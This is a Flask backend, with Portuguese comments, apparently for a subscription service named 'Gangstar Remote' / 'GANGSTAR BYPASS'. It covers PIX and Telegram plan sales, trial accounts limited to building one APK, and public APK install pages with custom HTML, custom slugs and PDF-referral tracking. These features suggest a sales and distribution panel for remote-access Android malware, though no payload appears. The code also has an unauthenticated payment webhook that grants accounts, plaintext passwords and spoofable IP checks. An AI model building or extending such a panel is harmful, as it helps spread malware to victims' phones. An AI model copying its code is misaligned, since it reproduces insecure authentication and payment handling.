        if plan == '7_dias':
            amount = 700.00
            plan_name = "GANGSTAR BYPASS - 7 Dias"
        elif plan == '15_dias':
            amount = 1000.00
            plan_name = "GANGSTAR BYPASS - 15 Dias"
        elif plan == '30_dias':
            amount = 1500.00
            plan_name = "GANGSTAR BYPASS - 30 Dias"
        else:
            return jsonify({"success": False, "message": "Plano inválido para GANGSTAR BYPASS."}), 400
    elif product == 'bypass' or not product:
        if plan == '15_dias':
            amount = 500.00
            plan_name = "BYPASS - 15 Dias"
        elif plan == '30_dias':
            amount = 700.00
            plan_name = "BYPASS - 30 Dias"
        else:
            return jsonify({"success": False, "message": "Plano inválido para BYPASS."}), 400
    else:
        return jsonify({"success": False, "message": "Produto inválido."}), 400
        
    db = load_data()
    username = session['username']
    user = db["users"].get(username)
    if not user:
        return jsonify({"success": False, "message": "Usuário não encontrado."}), 404
        
    # Instanciar o pedido antes para uso no failover
    order = {
        "id": generate_access_order_id(db),
        "requested_username": username,
        "is_renewal": True,
        "plan": plan_name,
        "sale_amount": amount,
        "status": "pending",
        "payment_method": "pix",
        "notes": f"Pedido de renovacao via PIX (Plano: {plan_name}). Aguardando confirmacao.",
        "created_at": datetime.now().isoformat(),
        "updated_at": datetime.now().isoformat(),
        "approved_at": None,
        "cancelled_at": None,
        "telegram_sent": False,
        "telegram_url": TELEGRAM_ACCESS_URL,
        "telegram_share_url": "",
        "telegram_deep_link": "",
        "telegram_message": "",
        "telegram_error": None
    }

    # Apenas o plano de R$ 1500.00 (GANGSTAR BYPASS 30 Dias) exige entrar em contato no Telegram para comprar
    if abs(amount - 1500.0) < 0.01:
        order['payment_method'] = 'telegram'
        order['notes'] += f"\n[Redirecionado para Suporte: Plano de Renovação de R$ 1500.0 exige contato direto no Telegram]"
        telegram_result = notify_telegram_access_order(order, db)
        order.update({
            "telegram_sent": bool(telegram_result.get('telegram_sent')),
            "telegram_url": telegram_result.get('telegram_url') or TELEGRAM_ACCESS_URL,
            "telegram_share_url": telegram_result.get('telegram_share_url') or '',
            "telegram_deep_link": telegram_result.get('telegram_deep_link') or '',
            "telegram_message": telegram_result.get('telegram_message') or ''
        })
        db.setdefault('access_orders', []).append(order)
        save_data(db)
        return jsonify({
            "success": True,
            "payment_method": "telegram",
            "message": "Para adquirir a renovação do plano de R$ 1500.00, por favor entre em contato diretamente comigo no Telegram. Seu pedido foi registrado.",
            "order_id": order['id'],
            "plan_name": plan_name,
            "telegram": telegram_result
        })

    # Gerar cobranca PIX via Pixagate (para todos os demais planos, incluindo o de R$ 1000.00)
    postback_url = f"{request.host_url.rstrip('/')}/webhook/pixgate"
    pix_response = create_pix_charge(
        amount=amount,
        cpf=clean_cpf,
        name=username,
        description=f"Renovacao {username} - {plan_name}",
        postback_url=postback_url
    )

    if not pix_response or 'pix' not in pix_response:
        # Fallback manual local gerando o QR Code estático local
        order['payment_method'] = 'pix_manual'
        manual_pix = generate_static_pix_payload(OWNER_PIX_KEY, amount, f"Renovacao {username}")
        order['pix_code'] = manual_pix
        order['notes'] += f"\n[PIX Manual de Renovação Gerado para chave {OWNER_PIX_KEY} devido a falha no gateway]"
        db.setdefault('access_orders', []).append(order)
        save_data(db)
        
        telegram_result = notify_telegram_access_order(order, db)
        order.update({
            "telegram_sent": bool(telegram_result.get('telegram_sent')),
            "telegram_url": telegram_result.get('telegram_url') or TELEGRAM_ACCESS_URL,
            "telegram_share_url": telegram_result.get('telegram_share_url') or '',
            "telegram_deep_link": telegram_result.get('telegram_deep_link') or '',
            "telegram_message": telegram_result.get('telegram_message') or ''
        })
        save_data(db)
        
        return jsonify({
            "success": True,
            "payment_method": "pix_manual",
            "order_id": order["id"],
            "pix_code": manual_pix,
            "plan_name": plan_name,
            "telegram": telegram_result
        }), 201

    order['pix_transaction_id'] = pix_response.get('id')
    order['pix_code'] = pix_response.get('pix')
    
    db.setdefault('access_orders', []).append(order)
    save_data(db)
    
    notify_admin(f"🔄 Solicitação de Renovação\n\nUsuário: {username}\nPlano: {plan_name}\nValor: R$ {amount:.2f}\nCPF: {clean_cpf}")
    
    return jsonify({
        "success": True,
        "payment_method": "pix",
        "order_id": order["id"],
        "pix_code": order["pix_code"],
        "plan_name": plan_name
    }), 201


@app.route('/webhook/pixgate', methods=['POST'])
def pixgate_webhook():
    """
    Webhook para confirmação de pagamento via Pixgate.
    """
    payload = request.json or {}
    print(f"Postback Pixgate recebido: {payload}")
    
    event = payload.get("event")
    transaction_id = payload.get("transaction_id")
    status = payload.get("status")
    
    if event == "transaction.paid" or status == "PAID":
        db = load_data()
        order = None
        for o in db.get('access_orders', []):
            if o.get('pix_transaction_id') == transaction_id:
                order = o
                break
                
        if not order:
            mkt_orders = db.setdefault('marketplace_orders', [])
            mkt_order = next((mo for mo in mkt_orders if mo.get('pix_transaction_id') == transaction_id), None)
            if mkt_order:
                if mkt_order.get('status') == 'approved':
                    return jsonify({"success": True, "message": "Pedido de marketplace já estava aprovado"}), 200
                now = datetime.now().isoformat()
                mkt_order['status'] = 'approved'
                mkt_order['updated_at'] = now
                
                target_username = mkt_order.get('username')
                product_id = mkt_order.get('product_id')
                product_name = mkt_order.get('product_name')
                
                target_user = db.get('users', {}).get(target_username)
                if target_user:
                    unlocked = target_user.setdefault('unlocked_addons', [])
                    if product_id not in unlocked:
                        unlocked.append(product_id)
                
                save_data(db)
                add_history(target_username, "Compra Ativada", f"Recurso '{product_name}' ativado automaticamente via pagamento PIX (Pixagate)")
                notify_admin(f"✅ Compra no Marketplace confirmada via Pixagate!\n\nUsuário: {target_username}\nRecurso: {product_name}\nValor: R$ {mkt_order.get('amount'):.2f}")
                return jsonify({"success": True, "message": "Pedido de marketplace aprovado"}), 200

        if order:
            if order.get('status') == 'approved':
                return jsonify({"success": True, "message": "Ordem já estava aprovada"}), 200
                
            now = datetime.now().isoformat()
            order['status'] = 'approved'
            order['updated_at'] = now
            order['approved_at'] = now
            order['paid_at'] = now
            order['notes'] = (order.get('notes') or '') + f"\n[PIX Confirmado via Pixgate em {now}]"
            
            # Atualiza também o referral / comissão
            referral = None
            for r in db.get('referrals', []):
                if r.get('access_order_id') == order['id']:
                    referral = r
                    break
            if referral:
                referral['status'] = 'approved'
                referral['approved_at'] = now
                referral['paid_at'] = now
                referral['notes'] = (referral.get('notes') or '') + f"\n[PIX Confirmado via Pixgate]"
            
            # Cria/Renova automaticamente o usuário na base de dados
            requested_username = order.get('requested_username')
            requested_password = order.get('password')
            plan_name = order.get('plan')
            is_renewal = order.get('is_renewal', False)
            
            days = 30
            if "7" in plan_name or "7_dias" in plan_name:
                days = 7
            elif "15" in plan_name or "15_dias" in plan_name:
                days = 15
            elif "30" in plan_name or "30_dias" in plan_name or "1_mes" in plan_name:
                days = 30
                
            if is_renewal:
                if requested_username in db.get('users', {}):
                    user_data = db['users'][requested_username]
                    current_expiry_str = user_data.get('expires_at')
                    if current_expiry_str:
                        try:
                            current_expiry = datetime.fromisoformat(current_expiry_str)
                            if current_expiry > datetime.now():
                                new_expiry = current_expiry + timedelta(days=days)
                            else:
                                new_expiry = datetime.now() + timedelta(days=days)
                        except Exception:
                            new_expiry = datetime.now() + timedelta(days=days)
                    else:
                        new_expiry = datetime.now() + timedelta(days=days)
                    
                    user_data['expires_at'] = new_expiry.isoformat()
                    user_data['status'] = 'active'
                    save_data(db)
                    add_history(requested_username, "Renovação PIX Automática", f"Acesso estendido por {days} dias via PIX. Novo vencimento: {new_expiry.strftime('%d/%m/%Y %H:%M:%S')}")
                    notify_admin(f"🔄 Acesso Renovado via PIX\n\nUsuário: {requested_username}\nPlano: {plan_name} (+{days} dias)\nNovo Vencimento: {new_expiry.strftime('%d/%m/%Y %H:%M:%S')}")
                    return jsonify({"success": True, "message": f"Acesso do usuário {requested_username} renovado por {days} dias"}), 200
                else:
                    return jsonify({"success": False, "message": "Usuário a ser renovado não encontrado"}), 404
            
            expires_at = (datetime.now() + timedelta(days=days)).isoformat()
            
            if requested_username not in db.get('users', {}):
                referrer_user = db.get('users', {}).get(order.get('referrer_username'), {})
                db.setdefault('users', {})[requested_username] = {
                    "password": requested_password,
                    "role": "operator",
                    "created_at": now,
                    "expires_at": expires_at,
                    "status": "active",
                    "max_sessions": 0,
                    "daily_apk_limit": 0,
                    "daily_apk_count": 0,
                    "daily_apk_reset_date": datetime.now().strftime("%Y-%m-%d"),
                    "team_id": referrer_user.get('team_id'),
                    "affiliate_commission_percent": AFFILIATE_DEFAULT_COMMISSION_PERCENT
                }
                print(f"Usuário {requested_username} criado automaticamente via PIX!")
                
            save_data(db)
            add_history("system", "Aprovação PIX Automática", f"Ordem {order['id']} paga via PIX. Conta {requested_username} ativada por {days} dias.")
            return jsonify({"success": True, "message": "Ordem aprovada e usuário criado com sucesso"}), 200
        else:
            return jsonify({"success": False, "message": "Ordem correspondente à transação não localizada"}), 404
            
    return jsonify({"success": False, "message": "Evento ou status inválido"}), 400


@app.route('/api/pixgate/status/<order_id>', methods=['GET'])
def check_pix_status(order_id):
    """
    Permite ao frontend consultar se o PIX foi pago e a ordem foi aprovada.
    """
    db = load_data()
    order = next((item for item in db.get('access_orders', []) if item.get('id') == order_id), None)
    if not order:
        return jsonify({"success": False, "message": "Ordem não encontrada"}), 404
        
    return jsonify({
        "success": True,
        "status": order.get('status'),
        "is_paid": order.get('status') == 'approved'
    })


@app.route('/admin/pix-stats', methods=['GET'])
def get_pix_stats():
    """
    Retorna métricas financeiras e transações do PIX para o painel administrativo.
    """
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login"}), 401
    db = load_data()
    current_user = session['username']
    current = db.get('users', {}).get(current_user, {})
    role = current.get('role')
    if role not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    orders = db.get('access_orders', [])
    # Filtra apenas ordens com payment_method == 'pix' ou que tenham pix_transaction_id
    pix_orders = [o for o in orders if o.get('payment_method') == 'pix' or o.get('pix_transaction_id')]
    
    total_revenue = 0.0
    paid_count = 0
    pending_count = 0
    total_count = len(pix_orders)
    
    for o in pix_orders:
        amount = _safe_float(o.get('sale_amount'), 0.0)
        status = o.get('status')
        if status == 'approved':
            total_revenue += amount
            paid_count += 1
        elif status == 'pending':
            pending_count += 1
            
    conversion_rate = (paid_count / total_count * 100.0) if total_count > 0 else 0.0
    
    # Ordenar transações por data de criação descrescente
    sorted_transactions = sorted(pix_orders, key=lambda x: x.get('created_at', ''), reverse=True)
    
    return jsonify({
        "success": True,
        "summary": {
            "total_revenue": total_revenue,
            "total_orders": total_count,
            "pending_orders": pending_count,
            "conversion_rate": round(conversion_rate, 2)
        },
        "transactions": [serialize_access_order(o, include_secret=False) for o in sorted_transactions]
    })



@app.route('/api/server-status', methods=['GET'])
def get_server_status():
    """Retorna o status global do servidor público."""
    db = load_data()
    return jsonify({"success": True, "status": db.get("server_status", "operational")})


@app.route('/admin/server-status', methods=['POST'])
def update_server_status():
    """Permite administradores atualizarem o status global do servidor."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login"}), 401
        
    db = load_data()
    current_user = session['username']
    current = db.get('users', {}).get(current_user, {})
    role = current.get('role')
    if role not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    payload = request.json or {}
    new_status = payload.get('status', 'operational')
    if new_status not in ('operational', 'maintenance'):
        return jsonify({"success": False, "message": "Status inválido"}), 400
        
    db["server_status"] = new_status
    save_data(db)
    add_history(current_user, "Alterar Status Servidor", f"Status alterado para: {new_status}")
    return jsonify({"success": True, "message": "Status do servidor atualizado com sucesso"})


@app.route('/admin/telegram-notifications', methods=['GET'])
def get_telegram_notifications():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login"}), 401
    db = load_data()
    current_user = session['username']
    current = db.get('users', {}).get(current_user, {})
    if current.get('role') not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    defaults = {
        "notify_trial_request": True,
        "notify_access_request": True,
        "notify_renewal_request": True,
        "notify_payment_success": True,
        "notify_payout_request": True
    }
    settings = db.get("telegram_notifications", defaults)
    # Ensure all keys are populated
    for key, val in defaults.items():
        settings.setdefault(key, val)
    return jsonify({"success": True, "settings": settings})


@app.route('/admin/telegram-notifications', methods=['POST'])
def save_telegram_notifications():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login"}), 401
    db = load_data()
    current_user = session['username']
    current = db.get('users', {}).get(current_user, {})
    if current.get('role') not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    payload = request.json or {}
    settings = db.setdefault("telegram_notifications", {})
    settings["notify_trial_request"] = bool(payload.get("notify_trial_request", True))
    settings["notify_access_request"] = bool(payload.get("notify_access_request", True))
    settings["notify_renewal_request"] = bool(payload.get("notify_renewal_request", True))
    settings["notify_payment_success"] = bool(payload.get("notify_payment_success", True))
    settings["notify_payout_request"] = bool(payload.get("notify_payout_request", True))
    
    save_data(db)
    add_history(current_user, "Notificações Telegram", "Preferências de alertas no Telegram atualizadas")
    return jsonify({"success": True, "message": "Configurações salvas."})


@app.route('/api/request-trial', methods=['POST'])
def request_trial_account():
    """Gera uma conta de teste de 30 minutos limitada a 1 APK para o usuário (1 por IP/Dispositivo)."""
    db = load_data()
    
    # Anti-Abuse: Captura avançada de IP real (Cloudflare, Reverse Proxy, Header Forwarded)
    ip_candidates = [
        request.headers.get("CF-Connecting-IP"),
        request.headers.get("X-Real-IP"),
        request.headers.getlist("X-Forwarded-For")[0] if request.headers.getlist("X-Forwarded-For") else None,
        request.remote_addr
    ]
    ip_addr = next((ip.strip() for ip in ip_candidates if ip and ip.strip()), request.remote_addr)
    
    payload = request.json or {}
    username = _affiliate_safe_text(payload.get('username'), 80)
    password = _affiliate_safe_text(payload.get('password'), 80)
    contact = _affiliate_safe_text(payload.get('contact'), 120)
    device_id = _affiliate_safe_text(payload.get('device_id'), 100)
    browser_fp = _affiliate_safe_text(payload.get('browser_fingerprint'), 120)
    
    if not username or not password or not contact:
        return jsonify({"success": False, "message": "Preencha todos os campos obrigatórios."}), 400
        
    if len(password) < 4:
        return jsonify({"success": False, "message": "A senha deve ter no mínimo 4 caracteres."}), 400
        
    if username in db.get("users", {}):
        return jsonify({"success": False, "message": "Esse nome de usuário já está em uso."}), 400

    # Trava Anti-Abuse 1: Limite por IP
    if ip_addr in db.get("trial_ips", []):
        return jsonify({"success": False, "message": "Acesso negado: Você já solicitou uma conta de teste neste endereço de IP."}), 400

    # Trava Anti-Abuse 2: Limite por Telegram/Contato
    contact_clean = contact.strip().lower().replace("@", "")
    for u, u_info in db.get("users", {}).items():
        existing_contact = u_info.get("contact", "").strip().lower().replace("@", "")
        if existing_contact and existing_contact == contact_clean:
            return jsonify({"success": False, "message": "Acesso negado: Este Telegram/Contato já foi utilizado em um teste."}), 400

    # Trava Anti-Abuse 3: Limite por Device ID / Hardware Hash
    if device_id and device_id in db.get("trial_device_ids", []):
        return jsonify({"success": False, "message": "Acesso negado: Este dispositivo já utilizou um teste gratuito."}), 400

    # Trava Anti-Abuse 4: Limite por Browser Fingerprint Hash
    if browser_fp and browser_fp in db.get("trial_browser_fps", []):
        return jsonify({"success": False, "message": "Acesso negado: Seu navegador já foi identificado em um teste anterior."}), 400
        
    import random
    verification_code = f"{random.randint(100000, 999999)}"
    
    # Se o Bot do Telegram estiver configurado, requer verificação. Caso contrário, ativa na hora.
    bot_token = get_telegram_bot_token()
    initial_status = "pending_verification" if bot_token else "active"
    
    # Expira em 30 minutos
    expires_at = (datetime.now() + timedelta(minutes=30)).isoformat()
    
    # Criar conta de teste limitada
    db.setdefault("users", {})[username] = {
        "password": password,
        "role": "operator",
        "created_at": datetime.now().isoformat(),
        "expires_at": expires_at,
        "status": initial_status,
        "builds": [],
        "team_id": None,
        "max_sessions": 1,
        "active_sessions": [],
        "daily_apk_limit": 1,
        "daily_apk_count": 0,
        "daily_apk_reset_date": datetime.now().strftime("%Y-%m-%d"),
        "affiliate_enabled": False,
        "affiliate_commission_percent": 0.0,
        "referral_code": "",
        "referred_by": None,
        "is_trial": True,
        "contact": contact,
        "verification_code": verification_code
    }
    
    # Registrar IP no Anti-Abuse log
    db.setdefault("trial_ips", []).append(ip_addr)
    # Registrar Device ID no Anti-Abuse log
    if device_id:
        db.setdefault("trial_device_ids", []).append(device_id)
    # Registrar Browser Fingerprint no Anti-Abuse log
    if browser_fp:
        db.setdefault("trial_browser_fps", []).append(browser_fp)
        
    save_data(db)
    
    add_history(username, "Solicitar Teste", f"Conta de teste criada | IP: {ip_addr}")
    notify_admin(f"🧪 Nova Solicitação de Teste\n\nUsuário: {username}\nContato: {contact}\nIP: {ip_addr}\nVerificação via Telegram: {'Sim' if bot_token else 'Não'}")
    
    if bot_token:
        return jsonify({
            "success": True,
            "need_verification": True,
            "verification_code": verification_code,
            "bot_username": BOT_USERNAME,
            "message": "Código de verificação gerado! Por favor, ative enviando o código para o Telegram."
        })
    else:
        return jsonify({
            "success": True,
            "need_verification": False,
            "message": "Conta de teste de 30 minutos criada com sucesso! Você pode compilar exatamente 1 APK."
        })


@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'GET':
        if 'username' in session:
            return redirect('/painel')
        return render_template('index.html')

    # Encontrar IP do Cliente
    ip_addr = request.remote_addr
    if request.headers.getlist("X-Forwarded-For"):
        ip_addr = request.headers.getlist("X-Forwarded-For")[0]

    # Verificar se o IP está bloqueado temporariamente por brute force
    now_time = datetime.now()
    if ip_addr in FAILED_LOGIN_ATTEMPTS:
        lock_info = FAILED_LOGIN_ATTEMPTS[ip_addr]
        if lock_info["blocked_until"] and now_time < lock_info["blocked_until"]:
            wait_sec = int((lock_info["blocked_until"] - now_time).total_seconds())
            return jsonify({"success": False, "message": f"Muitas tentativas falhas. Bloqueado por mais {wait_sec} segundos."}), 429

    data = request.json
    u = _affiliate_safe_text(data.get('username'), 80)
    p = _affiliate_safe_text(data.get('password'), 80)
    db = load_data()
    
    # Busca case-insensitive
    user_info = None
    real_username = None
    for existing_user in db.get('users', {}):
        if existing_user.lower() == u.lower():
            user_info = db['users'][existing_user]
            real_username = existing_user
            break

    if user_info and user_info.get('password') == p:
        u = real_username
        user_info = db['users'][u]
        if user_info.get("status") == "pending_verification":
            return jsonify({"success": False, "message": "Por favor, ative sua conta enviando o código para o bot do Telegram."}), 403
        if is_user_expired(user_info):
            return jsonify({"success": False, "message": "Expirado"}), 403
        
        # Verificar limite de sessões simultâneas
        pode_logar, sessoes_ativas, limite = check_session_limit(u)
        if not pode_logar:
            return jsonify({
                "success": False,
                "message": f"Limite de acessos atingido! Este login já está sendo usado em {sessoes_ativas} dispositivo(s). Limite: {limite}.",
                "limit_reached": True,
                "active_sessions": sessoes_ativas,
                "max_sessions": limite
            }), 403
        
        # Resetar tentativas falhas do IP
        if ip_addr in FAILED_LOGIN_ATTEMPTS:
            del FAILED_LOGIN_ATTEMPTS[ip_addr]
        
        # ==================== GOOGLE AUTHENTICATOR (2FA) ====================
        tf_token = str(uuid.uuid4())
        PENDING_2FA_TOKENS[tf_token] = {
            "username": u,
            "exp": datetime.now() + timedelta(minutes=5)
        }
        
        # Limpar tokens 2FA pendentes expirados
        now_dt = datetime.now()
        expired_tokens = [k for k, v in PENDING_2FA_TOKENS.items() if v["exp"] < now_dt]
        for k in expired_tokens:
            PENDING_2FA_TOKENS.pop(k, None)

        totp_enabled = user_info.get("totp_enabled", False)
        totp_secret = user_info.get("totp_secret")

        if totp_enabled and totp_secret:
            return jsonify({
                "success": False,
                "needs_2fa": True,
                "needs_2fa_setup": False,
                "two_factor_token": tf_token
            })

        # Se ainda não configurou o 2FA, gera chave e QR Code para configuração inicial
        secret = user_info.get("totp_temp_secret") or generate_totp_secret()
        user_info["totp_temp_secret"] = secret
        save_data(db)

        uri, qr_code_b64 = generate_totp_qr_and_uri(u, secret, issuer_name="Gangstar Remote")

        return jsonify({
            "success": False,
            "needs_2fa": True,
            "needs_2fa_setup": True,
            "two_factor_token": tf_token,
            "secret": secret,
            "qr_code": qr_code_b64
        })
        
    # Registrar tentativa falha de login (Brute-force protection)
    ip_info = FAILED_LOGIN_ATTEMPTS.setdefault(ip_addr, {"count": 0, "blocked_until": None})
    ip_info["count"] += 1
    if ip_info["count"] >= 5:
        # Bloquear IP por 3 minutos (180 segundos) após 5 tentativas incorretas
        ip_info["blocked_until"] = datetime.now() + timedelta(minutes=3)
        ip_info["count"] = 0 # resetar contagem após bloquear
        return jsonify({"success": False, "message": "Muitas tentativas incorretas. Bloqueado por 3 minutos."}), 429
        
    return jsonify({"success": False, "message": "Incorreto"}), 401


@app.route('/setup-2fa', methods=['POST'])
def setup_2fa():
    data = request.json or {}
    tf_token = data.get('two_factor_token')
    code = data.get('code')

    token_info = PENDING_2FA_TOKENS.get(tf_token)
    if not token_info or token_info["exp"] < datetime.now():
        return jsonify({"success": False, "message": "Sessão de verificação expirada. Faça login novamente."}), 401

    u = token_info["username"]
    db = load_data()
    user_info = db.get("users", {}).get(u)
    if not user_info:
        return jsonify({"success": False, "message": "Usuário não encontrado."}), 404

    temp_secret = user_info.get("totp_temp_secret")
    if not temp_secret:
        return jsonify({"success": False, "message": "Nenhuma chave 2FA pendente de ativação."}), 400

    if not verify_totp_code(temp_secret, code):
        return jsonify({"success": False, "message": "Código do Google Authenticator incorreto. Verifique o horário do celular e digite o código de 6 dígitos atual."}), 400

    # Ativa 2FA
    user_info["totp_secret"] = temp_secret
    user_info["totp_enabled"] = True
    user_info["totp_temp_secret"] = None

    PENDING_2FA_TOKENS.pop(tf_token, None)

    # Conclui login
    ip_addr = request.remote_addr
    if request.headers.getlist("X-Forwarded-For"):
        ip_addr = request.headers.getlist("X-Forwarded-For")[0]
    user_agent = request.headers.get("User-Agent", "Desconhecido")
    
    login_logs = user_info.setdefault("login_logs", [])
    login_logs.append({
        "ip": ip_addr,
        "user_agent": user_agent,
        "timestamp": datetime.now().isoformat()
    })
    if len(login_logs) > 20:
        user_info["login_logs"] = login_logs[-20:]

    session_token = str(uuid.uuid4())
    session.permanent = True
    session['username'] = u
    session['role'] = user_info.get('role', 'operator')
    session['session_token'] = session_token

    pode_logar, sessoes_ativas, limite = check_session_limit(u)
    sessions = user_info.setdefault("active_sessions", [])
    sessions = [s for s in sessions if s.get("token") != session_token]
    sessions.append({
        "token": session_token,
        "created_at": datetime.now().isoformat(),
        "last_seen": datetime.now().isoformat()
    })
    user_info["active_sessions"] = sessions
    save_data(db)

    add_history(u, "Login 2FA", f"Acesso 2FA configurado com sucesso | IP: {ip_addr}")
    return jsonify({"success": True, "role": session['role'], "username": u})


@app.route('/verify-2fa', methods=['POST'])
def verify_2fa():
    data = request.json or {}
    tf_token = data.get('two_factor_token')
    code = data.get('code')

    token_info = PENDING_2FA_TOKENS.get(tf_token)
    if not token_info or token_info["exp"] < datetime.now():
        return jsonify({"success": False, "message": "Sessão de verificação expirada. Faça login novamente."}), 401

    u = token_info["username"]
    db = load_data()
    user_info = db.get("users", {}).get(u)
    if not user_info:
        return jsonify({"success": False, "message": "Usuário não encontrado."}), 404

    totp_secret = user_info.get("totp_secret")
    if not user_info.get("totp_enabled") or not totp_secret:
        return jsonify({"success": False, "message": "2FA não está configurado para este usuário."}), 400

    if not verify_totp_code(totp_secret, code):
        return jsonify({"success": False, "message": "Código do Google Authenticator inválido ou expirado."}), 400

    PENDING_2FA_TOKENS.pop(tf_token, None)

    # Conclui login
    ip_addr = request.remote_addr
    if request.headers.getlist("X-Forwarded-For"):
        ip_addr = request.headers.getlist("X-Forwarded-For")[0]
    user_agent = request.headers.get("User-Agent", "Desconhecido")
    
    login_logs = user_info.setdefault("login_logs", [])
    login_logs.append({
        "ip": ip_addr,
        "user_agent": user_agent,
        "timestamp": datetime.now().isoformat()
    })
    if len(login_logs) > 20:
        user_info["login_logs"] = login_logs[-20:]

    session_token = str(uuid.uuid4())
    session.permanent = True
    session['username'] = u
    session['role'] = user_info.get('role', 'operator')
    session['session_token'] = session_token

    pode_logar, sessoes_ativas, limite = check_session_limit(u)
    sessions = user_info.setdefault("active_sessions", [])
    sessions = [s for s in sessions if s.get("token") != session_token]
    sessions.append({
        "token": session_token,
        "created_at": datetime.now().isoformat(),
        "last_seen": datetime.now().isoformat()
    })
    user_info["active_sessions"] = sessions
    save_data(db)

    add_history(u, "Login 2FA", f"Acesso 2FA verificado com sucesso | IP: {ip_addr}")
    return jsonify({"success": True, "role": session['role'], "username": u})


@app.route('/logout')
def logout():
    if 'username' in session:
        add_history(session['username'], "Logout", "Saida")
        # Remove a sessão ativa ao fazer logout
        if 'session_token' in session:
            remove_session(session['username'], session['session_token'])
    session.clear()
    return redirect(url_for('login'))


@app.route('/apk-links', methods=['GET', 'POST'])
def apk_links():
    if 'username' not in session:
        return jsonify({'error': 'Login'}), 401

    data = load_data()
    username = session['username']
    user = data.get('users', {}).get(username, {})
    role = session.get('role', user.get('role', 'operator'))

    if request.method == 'GET':
        links = get_visible_apk_links(data, username, role)
        links.sort(key=lambda item: item.get('created_at') or '', reverse=True)
        active_links = [link for link in links if link.get('active')]
        return jsonify({
            'links': links,
            'summary': {
                'total': len(links),
                'active': len(active_links),
                'downloads': sum(int(link.get('download_count') or 0) for link in links)
            }
        })

    file = request.files.get('file')
    if not file or not file.filename:
        return jsonify({'error': 'Envie um arquivo APK.'}), 400
    original_filename = secure_filename(file.filename)
    if not original_filename.lower().endswith('.apk'):
        return jsonify({'error': 'Arquivo inválido. Envie apenas arquivos .apk.'}), 400

    app_name = _apk_link_safe_text(request.form.get('app_name'), 120) or os.path.splitext(original_filename)[0] or 'Aplicativo'
    custom_slug = _apk_link_safe_text(request.form.get('custom_slug'), 50)
    if custom_slug:
        import re
        custom_slug = re.sub(r'[^a-z0-9\-_]', '', custom_slug.lower())
        if len(custom_slug) < 3:
            return jsonify({'error': 'O link personalizado deve ter pelo menos 3 caracteres.'}), 400
        if any(x.get('slug') == custom_slug or x.get('token') == custom_slug for x in data.get('apk_links', [])):
            return jsonify({'error': 'Este link personalizado já está em uso.'}), 400
        public_slug = custom_slug
    else:
        public_slug = generate_apk_public_slug(data)
        
    token = uuid.uuid4().hex + uuid.uuid4().hex[:8]
    stored_filename = f'{token}.apk'
    os.makedirs(app.config['APK_LINK_FOLDER'], exist_ok=True)
    os.makedirs(app.config['APK_LINK_LOGO_FOLDER'], exist_ok=True)
    stored_path = os.path.join(app.config['APK_LINK_FOLDER'], stored_filename)
    file.save(stored_path)
    size_bytes = os.path.getsize(stored_path) if os.path.exists(stored_path) else 0

    logo_filename = ''
    logo_file = request.files.get('logo')
    if logo_file and logo_file.filename:
        logo_original = secure_filename(logo_file.filename)
        logo_ext = os.path.splitext(logo_original)[1].lower()
        if logo_ext not in APK_LINK_ALLOWED_LOGO_EXTS:
            try:
                os.remove(stored_path)
            except Exception:
                pass
            return jsonify({'error': 'Logo inválida. Envie PNG, JPG, JPEG, WEBP ou GIF.'}), 400
        logo_filename = f'{token}{logo_ext}'
        logo_file.save(os.path.join(app.config['APK_LINK_LOGO_FOLDER'], logo_filename))

    record = {
        'id': token,
        'token': token,
        'slug': public_slug,
        'app_name': app_name,
        'original_filename': original_filename,
        'stored_filename': stored_filename,
        'logo_filename': logo_filename,
        'landing_title': _apk_link_safe_text(request.form.get('landing_title'), 140),
        'landing_description': _apk_link_safe_text(request.form.get('landing_description'), 600),
        'button_text': _apk_link_safe_text(request.form.get('button_text'), 80) or 'Baixar e instalar APK',
        'accent_color': _apk_link_safe_color(request.form.get('accent_color'), '#00bfff'),
        'custom_html': _apk_link_safe_multiline(request.form.get('custom_html'), APK_LINK_HTML_MAX_LEN),
        'owner_username': username,
        'team_id': user.get('team_id'),
        'size_bytes': size_bytes,
        'download_count': 0,
        'active': True,
        'created_at': datetime.now().isoformat(),
        'last_download_at': None
    }
    data.setdefault('apk_links', []).append(record)
    save_data(data)
    add_history(username, 'Link APK', f'Criou link de instalação para {app_name}')
    return jsonify({'success': True, 'link': serialize_apk_link_record(record)})


@app.route('/apk-links/<token>', methods=['DELETE'])
def delete_apk_link(token):
    if 'username' not in session:
        return jsonify({'error': 'Login'}), 401
    data = load_data()
    username = session['username']
    user = data.get('users', {}).get(username, {})
    role = session.get('role', user.get('role', 'operator'))
    link = find_apk_link(data, token)
    if not link:
        return jsonify({'error': 'Link não encontrado.'}), 404
    if not can_manage_apk_link(data, username, role, link):
        return jsonify({'error': 'Sem permissão.'}), 403
    link['active'] = False
    save_data(data)
    add_history(username, 'Link APK', f'Desativou link de instalação para {link.get("app_name", "Aplicativo")}')
    return jsonify({'success': True})


@app.route('/meuspp/<token>')
@app.route('/i/<token>')
def public_apk_install_page(token):
    data = load_data()
    link = find_apk_link(data, token)
    if not link or not link.get('active', True):
        return '''<!doctype html><html lang="pt-BR"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Link indisponível</title><style>body{margin:0;background:#0a0e27;color:#eaf7ff;font-family:Arial,sans-serif;display:grid;place-items:center;min-height:100vh}.card{max-width:480px;padding:28px;border:1px solid rgba(0,191,255,.25);border-radius:18px;background:rgba(255,255,255,.04);text-align:center}h1{color:#00bfff}</style></head><body><div class="card"><h1>Link indisponível</h1><p>Este APK não está ativo ou foi removido pelo responsável.</p></div></body></html>''', 404
    ref = request.args.get('ref')
    if ref == 'pdf':
        link['pdf_views'] = int(link.get('pdf_views') or 0) + 1
        save_data(data)
    public_slug = get_apk_public_slug(link)
    return render_apk_download_page(link, public_slug, ref=ref)


@app.route('/meuspp/<token>/logo')
@app.route('/i/<token>/logo')
def public_apk_logo(token):
    data = load_data()
    link = find_apk_link(data, token)
    if not link or not link.get('active', True):
        return jsonify({'error': 'Logo indisponível'}), 404
    logo_filename = secure_filename(link.get('logo_filename') or '')
